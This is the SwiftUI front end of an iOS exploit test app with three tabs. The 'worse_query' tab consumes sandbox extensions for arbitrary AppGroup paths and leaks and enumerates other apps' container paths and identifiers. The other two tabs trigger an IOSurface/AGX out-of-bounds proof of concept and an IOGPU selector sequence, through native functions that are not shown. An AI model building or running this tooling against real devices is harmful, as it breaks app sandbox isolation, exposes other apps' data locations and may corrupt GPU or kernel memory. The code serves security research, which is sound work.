import SwiftUI

struct RootTabView: View {
    var body: some View {
        TabView {
            WorseQueryTabView()
                .tabItem {
                    Label("Sandbox", systemImage: "lock.open")
                }
            F1OOBTabView()
                .tabItem {
                    Label("F1OOB-PoC", systemImage: "cpu")
                }
            GPUSubmitTabView()
                .tabItem {
                    Label("GPUSubmit", systemImage: "bolt.shield")
                }
        }
    }
}

struct WorseQueryTabView: View {
    @StateObject private var console = Console()
    @State private var sandboxHandle: Int64?
    @State private var appGroupID = "group.cc.forcequit.worse-query"
    @State private var path = "/private/var/mobile/Containers/Shared/AppGroup/"

    var body: some View {
        NavigationStack {
            Form {
                Section("App Group & Target") {
                    TextField("App Group ID", text: $appGroupID)
                        .autocorrectionDisabled(true)
                        .textInputAutocapitalization(.never)
                    TextField("Target Path", text: $path)
                        .disabled(sandboxHandle ?? -255 > 0)
                        .autocorrectionDisabled(true)
                        .textInputAutocapitalization(.never)
                }

                Section("Sandbox Extension (worse_query)") {
                    Button("Consume Sandbox Extension") {
                        sandboxHandle = consumeExtension(path)
                    }
                    .disabled(path.isEmpty || (sandboxHandle ?? -255 > 0))

                    Button("Release Sandbox Extension") {
                        releaseExtension(sandboxHandle ?? -255)
                        sandboxHandle = -255
                    }
                    .disabled((sandboxHandle ?? -255) < 0)
                }

                Section("Enumeration") {
                    Button("Get Paths (pathleak)") {
                        leakPaths(path)
                    }
                    Button("Get Paths (parentdir)") {
                        listPaths(path)
                    }
                }
                .disabled(path.isEmpty)

                Section("Console Log") {
                    ScrollView {
                        Text(console.output)
                            .font(.system(.footnote, design: .monospaced))
                            .textSelection(.enabled)
                            .frame(maxWidth: .infinity, alignment: .leading)
                    }
                    .frame(height: 220)

                    Button("Clear") {
                        console.output = ""
                    }
                }
            }
            .navigationTitle("worse_query")
            .navigationBarTitleDisplayMode(.inline)
            .onAppear {
                console.start()
            }
        }
    }

    func leakPaths(_ filter: String) {
        let files = FileManager.default
        let baselineURL = files.temporaryDirectory.appendingPathComponent(".baseline_\(UUID().uuidString)")
        var baselineInode: UInt64 = 0
        do {
            try "helloworld".write(to: baselineURL, atomically: true, encoding: .utf8)
            var baselineInfo = stat()
            if stat(baselineURL.path, &baselineInfo) == 0 {
                baselineInode = baselineInfo.st_ino
                print("baseline: \(baselineInode)")
            }
            try files.removeItem(at: baselineURL)
        } catch {
            print("Failed to get baseline inode: \(error)")
            return
        }

        print("Running pathleak...")
        DispatchQueue.global(qos: .userInitiated).async {
            let paths = pathleak(filter, baselineInode) ?? []
            DispatchQueue.main.async {
                print("Found \(paths.count) paths")
                for p in paths {
                    let h = consumeExtension(p)
                    if h > 0 {
                        var buf = [CChar](repeating: 0, count: 512)
                        let len = getxattr(p, "com.apple.containermanager.identifier", &buf, 511, 0, 0)
                        if len > 0 {
                            print("\(String(cString: buf)): \(p)")
                        }
                        releaseExtension(h)
                    }
                }
                print("Done!")
            }
        }
    }

    func listPaths(_ targetPath: String) {
        let handle = consumeExtension(targetPath)
        if handle < 0 {
            print("Failed to get parent directory extension!")
            return
        }
        let files = FileManager.default
        let root = URL(fileURLWithPath: targetPath)
        do {
            let enumerated = try files.contentsOfDirectory(at: root, includingPropertiesForKeys: [.isDirectoryKey], options: [.skipsHiddenFiles])
            for fileURL in enumerated {
                let rv = try fileURL.resourceValues(forKeys: [.isDirectoryKey])
                if rv.isDirectory == true {
                    let p = fileURL.path
                    print(p)
                    var buf = [CChar](repeating: 0, count: 512)
                    let len = getxattr(p, "com.apple.containermanager.identifier", &buf, 511, 0, 0)
                    if len > 0 {
                        print("\(String(cString: buf)): \(p)")
                    }
                }
            }
        } catch {
            print("Enumeration error: \(error)")
        }
        releaseExtension(handle)
    }

    func consumeExtension(_ targetPath: String) -> Int64 {
        if (sandboxHandle ?? -255) > 0 {
            print("already consumed sandbox token!")
            return sandboxHandle ?? -255
        }
        let alt = targetPath.contains("/var/mobile/Containers/Shared/AppGroup") && ProcessInfo.processInfo.operatingSystemVersion.majorVersion == 26
        let handle = worse_query(targetPath, appGroupID, alt, false)
        print("worse_query handle: \(handle)")
        return handle
    }

    func releaseExtension(_ handle: Int64) {
        guard handle >= 0 else { return }
        worse_query_release(handle)
        print("released sandbox extension!")
    }
}

struct F1OOBTabView: View {
    @State private var isRunning = false
    @State private var logText = "Ready. Tap Run F1OOB-PoC (IOSurface F1 -> AGX/Metal OOB)."

    var body: some View {
        NavigationStack {
            VStack(spacing: 12) {
                Button(action: triggerF1OOB) {
                    Text(isRunning ? "Running F1OOB-PoC..." : "Run F1OOB-PoC")
                        .font(.headline)
                        .frame(maxWidth: .infinity)
                        .padding()
                        .background(isRunning ? Color.gray : Color.orange)
                        .foregroundColor(.white)
                        .cornerRadius(10)
                }
                .disabled(isRunning)
                .padding(.horizontal)

                ScrollView {
                    Text(logText)
                        .font(.system(size: 11, design: .monospaced))
                        .textSelection(.enabled)
                        .frame(maxWidth: .infinity, alignment: .leading)
                        .padding()
                }
                .background(Color.black)
                .foregroundColor(.green)
                .cornerRadius(8)
                .padding(.horizontal)
            }
            .padding(.vertical)
            .navigationTitle("F1OOB-PoC")
            .navigationBarTitleDisplayMode(.inline)
        }
    }

    func triggerF1OOB() {
        isRunning = true
        logText = "Executing F1OOB-PoC...\n"
        DispatchQueue.global(qos: .userInitiated).async {
            f1oob_run()
            let output = f1oob_get_log()
            DispatchQueue.main.async {
                logText = output.isEmpty ? "Completed (no output)." : output
                isRunning = false
            }
        }
    }
}

struct GPUSubmitTabView: View {
    @State private var isRunning = false
    @State private var logText = "Ready. Tap Run GPUSubmit (IOGPU sel6 -> 14 -> 24 -> 12 -> 25)."

    var body: some View {
        NavigationStack {
            VStack(spacing: 12) {
                Button(action: triggerGPUSubmit) {
                    Text(isRunning ? "Running GPUSubmit..." : "Run GPUSubmit (v496)")
                        .font(.headline)
                        .frame(maxWidth: .infinity)
                        .padding()
                        .background(isRunning ? Color.gray : Color.green)
                        .foregroundColor(.white)
                        .cornerRadius(10)
                }
                .disabled(isRunning)
                .padding(.horizontal)

                ScrollView {
                    Text(logText)
                        .font(.system(size: 11, design: .monospaced))
                        .textSelection(.enabled)
                        .frame(maxWidth: .infinity, alignment: .leading)
                        .padding()
                }
                .background(Color.black)
                .foregroundColor(.green)
                .cornerRadius(8)
                .padding(.horizontal)
            }
            .padding(.vertical)
            .navigationTitle("GPUSubmit")
            .navigationBarTitleDisplayMode(.inline)
        }
    }

    func triggerGPUSubmit() {
        isRunning = true
        logText = "Executing IOGPU submit matrix...\n"
        DispatchQueue.global(qos: .userInitiated).async {
            run_all()
            if let path = log_path(), let diskLog = try? String(contentsOfFile: path, encoding: .utf8) {
                DispatchQueue.main.async {
                    logText = diskLog
                    isRunning = false
                }
            } else {
                DispatchQueue.main.async {
                    logText = "Finished. Check Documents/Natsuk1All/ for run logs."
                    isRunning = false
                }
            }
        }
    }
}
